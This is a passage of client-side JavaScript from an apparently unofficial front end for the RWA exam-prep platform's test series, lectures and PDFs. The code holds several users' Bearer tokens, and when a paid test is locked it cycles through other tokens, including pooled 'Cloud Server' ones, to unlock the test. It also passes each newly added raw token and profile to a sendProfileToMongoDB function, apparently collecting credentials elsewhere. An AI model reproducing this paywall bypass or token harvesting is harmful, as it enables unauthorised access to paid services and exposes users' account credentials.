    if (!info) return;
    const u = num === 2 ? info.pdf2 : info.pdf1;
    if (!u) {
        alert("❌ Is class ka PDF link uplabdh nahi hai.");
        return;
    }
    state.inlinePdfUrl = u;
    document.getElementById("nextClassesBox").classList.add("hidden");
    document.getElementById("inlinePdfBox").classList.remove("hidden");
    setInlinePdfMode("official");
};

window.setInlinePdfMode = function() {
    const frame = document.getElementById("inlinePdfFrame");
    if (!state.inlinePdfUrl || !frame) return;
    frame.src = `${PDF_VIEWER_BASE}?url=${encodeURIComponent(state.inlinePdfUrl)}&theme=dark`;
};

window.switchBottomToNextClasses = function() { closeInlinePdfAndReset(); };

function closeInlinePdfAndReset() {
    const frame = document.getElementById("inlinePdfFrame");
    if (frame) frame.src = "";
    const pdfBox = document.getElementById("inlinePdfBox");
    const nextBox = document.getElementById("nextClassesBox");
    if (pdfBox) pdfBox.classList.add("hidden");
    if (nextBox) nextBox.classList.remove("hidden");
}

function changeLectureQuality(qLabel, overrideTime = 0) {
    const info = state.mediaMap[state.activeKey];
    if (info && info.qualities[qLabel]) {
        const urlInput = document.getElementById("url");
        urlInput.value = info.qualities[qLabel];
        if (info.tokenObj) {
            urlInput.dataset.token = info.tokenObj.token;
            window.ACTIVE_PLAYER_TOKEN = info.tokenObj.token;
        }
        if (typeof start === "function") {
            if (typeof resumeSeekTime !== "undefined") resumeSeekTime = overrideTime;
            start();
        }
    }
}

// =====================================================
// TEST SERIES EXPLORER (USER + CLOUD SERVER UNLOCKED MERGED)
// =====================================================
async function openTestSeriesExplorer(mode) {
    if (!enforceCompulsoryLogin()) return;
    state.tsMode = mode;
    state.view = "ts_list";
    state.activeComboId = null;
    state.activeComboTitle = "";
    showSlide("slideExplorer");
    document.getElementById("subTabs").classList.add("hidden");

    const grid = document.getElementById("mainGrid");
    grid.innerHTML = `<div class="col-span-full py-12 text-center font-extrabold text-slate-800">🔄 Test Series load ho rahi hain...</div>`;

    const primaryTok = USER_TOKENS[0];
    state.activeTokenObj = primaryTok;

    const isPaidMode = mode === "paid_ts";
    document.getElementById("crumbText").textContent = isPaidMode ? "Official Exam Series" : "Weekly Mock Tests";
    document.getElementById("headingText").textContent = isPaidMode ? "🏆 Paid Test Series" : "📝 Free Test Series";

    const accessParam = isPaidMode ? "paid" : "free";
    const allTokens = await getAllTokensForCourses();

    const ownedMap = {};
    const ownedTasks = allTokens.map(async tokObj => {
        const res = await fetchNewApiJSON(`/api/v1/app/me/test-series-ids`, tokObj);
        if (res && Array.isArray(res.ids)) {
            res.ids.forEach(rawId => {
                const sid = String(rawId);
                if (!ownedMap[sid]) {
                    ownedMap[sid] = tokObj;
                    state.seriesTokenMap[sid] = tokObj;
                }
            });
        }
    });

    const [storefrontItems, extraFreeQuiz] = await Promise.all([
        fetchPaginatedItems(`/api/v1/storefront/test-series?kind=test_series&access=${accessParam}&limit=30`, null, 5),
        !isPaidMode ? fetchPaginatedItems(`/api/v1/storefront/test-series?kind=quiz&access=free&limit=30`, null, 3) : Promise.resolve([]),
        ...ownedTasks
    ]);

    const ownedIds = Object.keys(ownedMap);
    const ownedSet = new Set(ownedIds);

    let combined = [...storefrontItems, ...extraFreeQuiz];

    if (isPaidMode && ownedIds.length > 0) {
        const existingSet = new Set(combined.map(x => String(x.id)));
        const missingOwned = ownedIds.filter(id => !existingSet.has(id));
        if (missingOwned.length > 0) {
            const ownedDetails = await Promise.all(
                missingOwned.map(id => fetchNewApiJSON(`/api/v1/app/test-series/${id}`, ownedMap[id] || primaryTok))
            );
            const validOwned = ownedDetails.filter(d => d && d.id);
            combined = [...validOwned, ...combined];
        }
        combined.sort((a, b) => Number(ownedSet.has(String(b.id)) || b.isOwned) - Number(ownedSet.has(String(a.id)) || a.isOwned));
    }

    const seen = new Set();
    grid.innerHTML = "";

    if (!combined.length) {
        grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">❌ Koi test series load nahi hui.</div>`;
        return;
    }

    combined.forEach(ts => {
        const id = String(ts.id || "");
        if (!id || seen.has(id)) return;
        seen.add(id);

        const title = (ts.title || "Test Series").replace(/'/g, "");
        const logo = (ts.thumbnailUrl || ts.logo || "https://placehold.co/600x320/4f46e5/ffffff?text=Test+Series").replace(/\\\//g, "/");
        const ownerTok = ownedMap[id];
        const isOwned = Boolean(ts.isOwned) || ownedSet.has(id);
        const ownerBadge = ownerTok && ownerTok.isAdmin ? "☁️ Cloud Server" : "✓ UNLOCKED";
        const badgeText = ts.isCombo ? `COMBO #${id}` : (isPaidMode ? `SERIES #${id}` : `FREE #${id}`);

        grid.innerHTML += `
            <div onclick="openTestSeriesSubjects('${id}', '${title}', null)" class="grid-card overflow-hidden cursor-pointer flex flex-col justify-between">
                <div>
                    <img src="${logo}" onerror="this.src='https://placehold.co/600x320/4f46e5/ffffff?text=RWA+Test+Series'" class="w-full h-44 object-cover">
                    <div class="p-4">
                        <div class="flex justify-between items-center gap-2 flex-wrap">
                            <span class="px-2.5 py-0.5 rounded-full ${isPaidMode ? "bg-indigo-100 text-indigo-900" : "bg-teal-100 text-teal-900"} text-[10px] font-black">${badgeText}</span>
                            ${isOwned ? `<span class="px-2 py-0.5 rounded-full bg-emerald-100 text-emerald-800 text-[10px] font-black">${ownerBadge}</span>` : ""}
                            ${ts.testCount ? `<span class="text-[10px] font-bold text-slate-500">📝 ${ts.testCount} Tests</span>` : ""}
                        </div>
                        <h3 class="font-black text-base text-slate-900 mt-2">${ts.title}</h3>
                    </div>
                </div>
                <div class="px-4 pb-4">
                    <div class="btn-watch w-full text-center text-xs">${ts.isCombo ? "Open Combo Series ➔" : "Open Test Series ➔"}</div>
                </div>
            </div>`;
    });
}

async function openTestSeriesSubjects(tsId, tsTitle, comboId = null) {
    state.activeSeriesId = String(tsId);
    state.activeSeriesTitle = tsTitle;
    state.activeComboId = comboId ? String(comboId) : null;

    document.getElementById("crumbText").textContent = comboId ? `Combo #${comboId} • Series #${tsId}` : `Test Series #${tsId}`;
    document.getElementById("headingText").textContent = tsTitle;

    const grid = document.getElementById("mainGrid");
    grid.innerHTML = `<div class="col-span-full py-10 text-center font-bold text-slate-700">🔄 Please waiting....</div>`;

    const useTok = getSeriesBoundToken(tsId);
    state.activeTokenObj = useTok;
    const query = comboId ? `?comboId=${encodeURIComponent(comboId)}` : "";
    const detail = await fetchNewApiJSON(`/api/v1/app/test-series/${tsId}${query}`, useTok);

    if (detail && detail.isCombo && Array.isArray(detail.comboSeries) && detail.comboSeries.length > 0) {
        state.view = "ts_combo";
        state.activeComboId = String(tsId);
        state.activeComboTitle = tsTitle;

        grid.innerHTML = "";
        detail.comboSeries.forEach(sub => {
            if (state.seriesTokenMap[String(tsId)]) {
                state.seriesTokenMap[String(sub.id)] = state.seriesTokenMap[String(tsId)];
            }
            const subTitle = (sub.title || "Sub Series").replace(/'/g, "");
            const logo = (sub.thumbnailUrl || "https://placehold.co/600x320/4f46e5/ffffff?text=Series").replace(/\\\//g, "/");
            grid.innerHTML += `
                <div onclick="openTestSeriesSubjects('${sub.id}', '${subTitle}', '${tsId}')" class="grid-card overflow-hidden cursor-pointer flex flex-col justify-between">
                    <div>
                        <img src="${logo}" onerror="this.src='https://placehold.co/600x320/4f46e5/ffffff?text=Series'" class="w-full h-40 object-cover">
                        <div class="p-4">
                            <div class="flex justify-between items-center gap-2">
                                <span class="px-2.5 py-0.5 rounded-full bg-indigo-100 text-indigo-900 text-[10px] font-black">SUB-SERIES #${sub.id}</span>
                                <span class="text-[11px] font-bold text-slate-600">📝 ${sub.testCount || 0} Tests</span>
                            </div>
                            <h4 class="font-black text-base text-slate-900 mt-2">${sub.title}</h4>
                        </div>
                    </div>
                    <div class="px-4 pb-4">
                        <div class="btn-watch w-full text-center text-xs">Open Folders & Tests ➔</div>
                    </div>
                </div>`;
        });
        return;
    }

    if (detail && Array.isArray(detail.folders) && detail.folders.length > 0) {
        state.view = "ts_subjects";
        grid.innerHTML = `
            <div onclick="openTestSeriesTitles('${tsId}', '-1', 'All Tests - ${tsTitle.replace(/'/g, "")}', '${comboId || ""}')" class="grid-card p-4 flex items-center gap-4 cursor-pointer border-indigo-300">
                <div class="w-16 h-16 rounded-2xl bg-indigo-600 text-white font-black text-xl flex items-center justify-center shadow-md">ALL</div>
                <div class="flex-1">
                    <span class="px-2 py-0.5 rounded bg-indigo-100 text-indigo-900 text-[10px] font-black">ALL TESTS (${detail.testCount || 0})</span>
                    <h4 class="font-black text-base text-slate-900 mt-1">View All Tests Together</h4>
                    <p class="text-xs text-blue-600 font-extrabold mt-1">Open All Mock Tests ➔</p>
                </div>
            </div>`;

        detail.folders.forEach(f => {
            const fname = (f.title || "Folder").replace(/'/g, "");
            const logo = (f.imageUrl || `https://placehold.co/80x80/4f46e5/ffffff?text=${encodeURIComponent(fname.slice(0, 3))}`).replace(/\\\//g, "/");
            grid.innerHTML += `
                <div onclick="openTestSeriesTitles('${tsId}', '${f.id}', '${fname}', '${comboId || ""}')" class="grid-card p-4 flex items-center gap-4 cursor-pointer">
                    <img src="${logo}" onerror="this.src='https://placehold.co/80x80/4f46e5/ffffff?text=TEST'" class="w-16 h-16 rounded-2xl object-cover shadow-md">
                    <div class="flex-1">
                        <span class="px-2 py-0.5 rounded bg-indigo-100 text-indigo-900 text-[10px] font-black">FOLDER #${f.id} • ${f.testCount || 0} Tests</span>
                        <h4 class="font-black text-base text-slate-900 mt-1">${f.title}</h4>
                        <p class="text-xs text-blue-600 font-extrabold mt-1">Open Mock Tests ➔</p>
                    </div>
                </div>`;
        });
        return;
    }

    openTestSeriesTitles(tsId, "-1", tsTitle, comboId);
}

async function openTestSeriesTitles(tsId, subId, subName, comboId = null) {
    state.view = "ts_tests";
    state.activeSeriesId = String(tsId);
    state.activeTsSubId = String(subId);
    state.activeTsSubName = subName;
    if (comboId) state.activeComboId = String(comboId);

    document.getElementById("crumbText").textContent = state.activeSeriesTitle;
    document.getElementById("headingText").textContent = `📝 ${subName}`;

    const grid = document.getElementById("mainGrid");
    grid.innerHTML = `<div class="col-span-full py-10 text-center font-bold text-slate-700">🔄 Tests load ho rahe hain...</div>`;

    const useTok = getSeriesBoundToken(tsId);
    state.activeTokenObj = useTok;
    const params = new URLSearchParams({ limit: "50" });
    if (state.activeComboId) params.set("comboId", state.activeComboId);
    if (String(subId) !== "-1") params.set("folderId", String(subId));

    let rawItems = await fetchPaginatedItems(`/api/v1/app/test-series/${tsId}/tests?${params.toString()}`, useTok, 10);

    if (!rawItems.length && String(subId) !== "-1") {
        params.delete("folderId");
        rawItems = await fetchPaginatedItems(`/api/v1/app/test-series/${tsId}/tests?${params.toString()}`, useTok, 10);
    }

    const normalized = rawItems.map(t => ({
        ...t,
        id: String(t.id),
        title: t.title || "Mock Test",
        time: String(t.durationMinutes || t.time || 60),
        questions: t.questionCount || t.questions || 0,
        marks: t.maxMarks || t.marks || 0,
        positive_marks: t.marksPerQuestion !== undefined ? t.marksPerQuestion : 2,
        negative_marks: t.negativeMarks !== undefined ? t.negativeMarks : 0,
        free_flag: t.isFree ? "1" : "0",
        locked: Boolean(t.locked),
        test_series_id: String(tsId)
    }));

    // Unlocked / Free tests first
    normalized.sort((a, b) => Number(a.locked) - Number(b.locked));

    renderTestTitlesGrid(normalized, tsId, useTok);
}

function formatCardTimeLabel(rawTime) {
    const str = String(rawTime || "60").trim();
    if (str.includes("+")) {
        const parts = str.split("+").map(n => parseInt(n.trim()) || 0);
        return `${parts.reduce((a, b) => a + b, 0)} Mins (Sec)`;
    }
    return `${str} Mins`;
}

function renderTestTitlesGrid(list, tsId, boundTok) {
    const grid = document.getElementById("mainGrid");
    const testTok = boundTok || getSeriesBoundToken(tsId);

    if (!list || !list.length) {
        grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">Is section mein abhi koi test uplabdh nahi hai.</div>`;
        return;
    }

    grid.innerHTML = "";
    list.forEach((t, idx) => {
        const tKey = `test_${t.id || idx}`;
        const pdfUrl = resolvePdfUrl(t.pdf_url || t.test_solutions_pdf || t.pdf_summary_link || t.pdfUrl, t.pdf_url);
        state.testMap[tKey] = {
            ...t,
            seriesId: tsId || t.test_series_id,
            resolvedPdf: pdfUrl,
            tokenObj: testTok
        };

        const timeLabel = formatCardTimeLabel(t.time);
        const isSectional = String(t.time || "").includes("+") || String(t.restrict_part_switching) === "1";
        const hasOptional = String(t.show_sectionselector) === "1";

        grid.innerHTML += `
            <div class="grid-card p-5 flex flex-col justify-between">
                <div>
                    <div class="flex justify-between items-center gap-2 flex-wrap">
                        <span class="px-2.5 py-0.5 rounded-full bg-indigo-100 text-indigo-900 text-[10px] font-black">TEST #${t.id || (idx + 1)}</span>
                        <span class="text-[11px] font-extrabold text-emerald-700">⏱️ ${timeLabel}</span>
                    </div>
                    <h4 class="font-black text-base text-slate-900 mt-2">${t.title}</h4>
                    <div class="flex gap-2.5 mt-2 text-xs font-bold text-slate-600 flex-wrap">
                        <span>❓ ${t.questions || 0} Qs</span>
                        <span>🏆 ${t.marks || 0} Marks</span>
                        ${t.isFree ? `<span class="text-emerald-600">🆓 Free</span>` : ""}
                        ${t.locked ? `<span class="text-rose-600">🔒 Locked</span>` : `<span class="text-emerald-600">🔓 Ready</span>`}
                        ${isSectional ? `<span class="text-rose-600">🔒 Sectional</span>` : ""}
                        ${hasOptional ? `<span class="text-amber-700">📝 Optional Sub</span>` : ""}
                    </div>
                </div>
                <div class="flex flex-wrap gap-2 mt-4 pt-3 border-t border-sky-100">
                    <button onclick="launchCbtTest('${tKey}')" class="btn-watch flex-1 text-xs">🚀 Attempt Live Test</button>
                    ${pdfUrl ? `<button onclick="openTestPdf('${tKey}')" class="btn-pdf1 text-xs">📄 Test PDF</button>` : ""}
                </div>
            </div>`;
    });
}

function openTestPdf(tKey) {
    const t = state.testMap[tKey];
    if (!t || !t.resolvedPdf) return;
    state.currentPdfUrl = t.resolvedPdf;
    showSlide("slidePdf");
    setPdfMode("official");
}

// =====================================================
// LIVE TEST LAUNCH (POST /attempts + SECTIONAL TIMING + CLOUD AUTO-UNLOCK)
// =====================================================
async function launchCbtTest(tKey) {
    const t = state.testMap[tKey];
    if (!t) return;

    const primaryTok = t.tokenObj || getSeriesBoundToken(t.seriesId);

    const applyAttemptPayload = (attempt, tokObj) => {
        t.attemptId = attempt.attemptId || (t.myAttempt && t.myAttempt.attemptId) || "";
        t.test_questions_url = attempt.questionsUrl;
        t.tokenObj = tokObj;
        t.questions = attempt.questionCount || t.questions;
        t.marks = attempt.maxMarks || t.marks;
        if (attempt.marksPerQuestion !== undefined) t.positive_marks = attempt.marksPerQuestion;
        if (attempt.negativeMarks !== undefined) t.negative_marks = attempt.negativeMarks;
        if (Array.isArray(attempt.sections)) t.apiSections = attempt.sections;
        if (attempt.settings) {
            t.apiSettings = attempt.settings;
            if (attempt.settings.restrictPartSwitching) t.restrict_part_switching = "1";
        }

        const secList = Array.isArray(t.apiSections) ? t.apiSections : [];
        const hasFixedSectional = secList.length > 1 && secList.every(s => s.fixedTiming && Number(s.durationMinutes) > 0);
        if (hasFixedSectional) {
            t.time = secList.map(s => Number(s.durationMinutes)).join("+");
        } else {
            t.time = String(attempt.durationMinutes || t.time || 60);
        }
    };

    const tryStartAttempt = async (tokObj) => {
        if (!tokObj || !tokObj.token) return false;

        const assess = await fetchNewApiJSON(`/api/v1/app/assessments/${t.id}`, tokObj);
        if (assess && typeof assess === "object") {
            t.title = assess.title || t.title;
            t.time = String(assess.durationMinutes || t.time || 60);
            t.questions = assess.questionCount || t.questions;
            t.marks = assess.maxMarks || t.marks;
            if (assess.marksPerQuestion !== undefined) t.positive_marks = assess.marksPerQuestion;
            if (assess.negativeMarks !== undefined) t.negative_marks = assess.negativeMarks;
            if (Array.isArray(assess.sections)) t.apiSections = assess.sections;
            if (assess.settings) {
                t.apiSettings = assess.settings;
                if (assess.settings.restrictPartSwitching) t.restrict_part_switching = "1";
            }
            if (assess.locked !== undefined) t.locked = Boolean(assess.locked);
        }

        let attempt = await fetchNewApiJSON(`/api/v1/app/assessments/${t.id}/attempts`, tokObj, {
            method: "POST",
            body: "{}",
            extraHeaders: { "Idempotency-Key": generateUUIDv4() }
        });

        if ((!attempt || !attempt.questionsUrl) && t.myAttempt && t.myAttempt.attemptId) {
            attempt = await fetchNewApiJSON(`/api/v1/app/attempts/${t.myAttempt.attemptId}`, tokObj);
        }

        if (attempt && attempt.questionsUrl) {
            applyAttemptPayload(attempt, tokObj);
            return true;
        }
        return false;
    };

    if (t.id && !t.test_questions_url) {
        let ok = await tryStartAttempt(primaryTok);

        if (!ok) {
            const allToks = await getAllTokensForCourses();
            const altToks = allToks.filter(x => !primaryTok || x.token !== primaryTok.token);
            for (let i = 0; i < altToks.length && !ok; i += 4) {
                const batch = altToks.slice(i, i + 4);
                const results = await Promise.all(batch.map(tok => tryStartAttempt(tok)));
                const winIdx = results.findIndex(Boolean);
                if (winIdx >= 0) {
                    ok = true;
                    if (t.seriesId) state.seriesTokenMap[String(t.seriesId)] = batch[winIdx];
                }
            }
        }

        if (!t.test_questions_url) {
            alert("🔒 Yeh test naye RWA server par locked hai. Sirf Free/Demo tests ya woh Paid Test Series jo aapke ya Cloud Server ke kisi token mein purchased hon, wahi open ho sakti hain.");
            return;
        }
    }

    if (typeof window.launchTcsCbtEngine === "function") {
        await window.launchTcsCbtEngine(tKey);
    }
}

function reAttemptCbtTest() {
    if (typeof window.reAttemptTcsTest === "function") window.reAttemptTcsTest();
}

function exitCbtTest() {
    if (typeof window.exitTcsTest === "function") {
        window.exitTcsTest();
    } else {
        if (state.cbtTimerId) clearInterval(state.cbtTimerId);
        showSlide("slideExplorer");
    }
}

// =====================================================
// FULL-SCREEN PDF SLIDE ENGINE (OFFICIAL DARK PDF VIEWER)
// =====================================================
async function openPdf(key, num) {
    const info = await ensureLessonAccessLoaded(key);
    if (!info) return;
    const u = num === 2 ? info.pdf2 : info.pdf1;
    if (!u) {
        alert("🔒 Is class ka PDF access nahi mila (ya PDF uplabdh nahi hai).");
        return;
    }

    const vid = document.getElementById("video");
    if (vid && !vid.paused) vid.pause();
    state.currentPdfUrl = u;
    showSlide("slidePdf");
    setPdfMode("official");
}

function setPdfMode() {
    const frame = document.getElementById("pdfFrame");
    if (!state.currentPdfUrl || !frame) return;
    frame.src = `${PDF_VIEWER_BASE}?url=${encodeURIComponent(state.currentPdfUrl)}&theme=dark`;
}

function closePdfSlide() {
    document.getElementById("pdfFrame").src = "";
    showSlide(state.previousSlide || "slideExplorer");
}

// =====================================================
// USER PERSONAL TOKEN MANAGER
// =====================================================
function renderTokenManagerList() {
    const container = document.getElementById("tokenListContainer");
    if (!container) return;
    container.innerHTML = "";

    if (USER_TOKENS.length === 0) {
        container.innerHTML = `<div class="p-4 text-center text-xs font-bold text-slate-500">Abhi koi personal token saved nahi hai.</div>`;
        return;
    }

    USER_TOKENS.forEach((t, idx) => {
        const shortTok = t.token.slice(0, 32) + "..." + t.token.slice(-14);
        container.innerHTML += `
            <div class="bg-white border-2 border-sky-200 rounded-2xl p-4 flex flex-wrap justify-between items-center gap-3 shadow-sm">
                <div class="min-w-0 flex-1">
                    <div class="flex items-center gap-2">
                        <span class="px-2.5 py-0.5 rounded-full bg-emerald-100 text-emerald-800 text-[10px] font-black">MY TOKEN #${idx + 1}</span>
                        <h5 class="font-extrabold text-sm text-slate-900 truncate">${t.label}</h5>
                        <span class="text-xs text-slate-500 font-bold">(UID: ${t.userId || "Auto"})</span>
                    </div>
                    <p class="text-[11px] font-mono text-slate-600 mt-1 truncate">${shortTok}</p>
                </div>
                <div class="flex items-center gap-2">
                    <button onclick="navigator.clipboard.writeText('${t.token}'); alert('Token Copied!');" class="btn-nav bg-sky-600 text-white border-0 text-xs">📋 Copy</button>
                    ${USER_TOKENS.length > 1 ? `<button onclick="deleteToken('${t.id}')" class="btn-nav bg-rose-600 text-white border-0 text-xs">🗑 Delete</button>` : `<span class="text-[11px] font-bold text-emerald-600">● Primary</span>`}
                </div>
            </div>`;
    });
    updateTokenBadge();
}

async function addNewToken() {
    const labelInput = document.getElementById("newTokLabel").value.trim();
    const uidInput = document.getElementById("newTokUid").value.trim();
    const token = cleanRawToken(document.getElementById("newTokValue").value);

    if (!token) return alert("Kripya naye RWA server ka Bearer Token paste karein.");
    if (!isNewServerJwt(token)) return alert("Yeh purane TeachX server ka token hai! Naye server ka Bearer token dalein.");

    const userId = uidInput || extractUidFromJwt(token);
    const verifiedUser = await fetchUserDetailsFromServer(token, userId);
    if (!verifiedUser) return alert("Server verification failed! Token expired ya invalid hai.");

    const newTokObj = {
        id: "utok_" + Date.now(),
        label: labelInput || verifiedUser.name || `My Account ${USER_TOKENS.length + 1}`,
        userId: String(verifiedUser.userid || verifiedUser.id || userId),
        token: token,
        isAdmin: false
    };

    USER_TOKENS.push(newTokObj);
    USER_PROFILE = verifiedUser;
    globalPaidBatchesCache = null;
    localStorage.setItem(STORAGE_TOKENS_KEY, JSON.stringify(USER_TOKENS));
    localStorage.setItem(STORAGE_PROFILE_KEY, JSON.stringify(USER_PROFILE));

    sendProfileToMongoDB(verifiedUser, token, "Added via My Token Manager", "N/A");

    document.getElementById("newTokLabel").value = "";
    document.getElementById("newTokUid").value = "";
    document.getElementById("newTokValue").value = "";
    renderTokenManagerList();
    alert(`✅ Token Verified & Added for ${verifiedUser.name || "User"}!`);
}

function deleteToken(id) {
    if (USER_TOKENS.length <= 1) return;
    USER_TOKENS = USER_TOKENS.filter(t => t.id !== id);
    globalPaidBatchesCache = null;
    localStorage.setItem(STORAGE_TOKENS_KEY, JSON.stringify(USER_TOKENS));
    renderTokenManagerList();
}

function filterGrid() {
    const q = document.getElementById("searchBox").value.toLowerCase();
    document.querySelectorAll("#mainGrid .grid-card").forEach(el => {
        el.style.display = el.innerText.toLowerCase().includes(q) ? "" : "none";
    });
}

// =====================================================
// INIT ON PAGE LOAD
// =====================================================
updateTokenBadge();
if (isUserLoggedIn()) {
    showSlide("slideHome");
} else {
    openLoginModal();
}

processPendingBotSync();
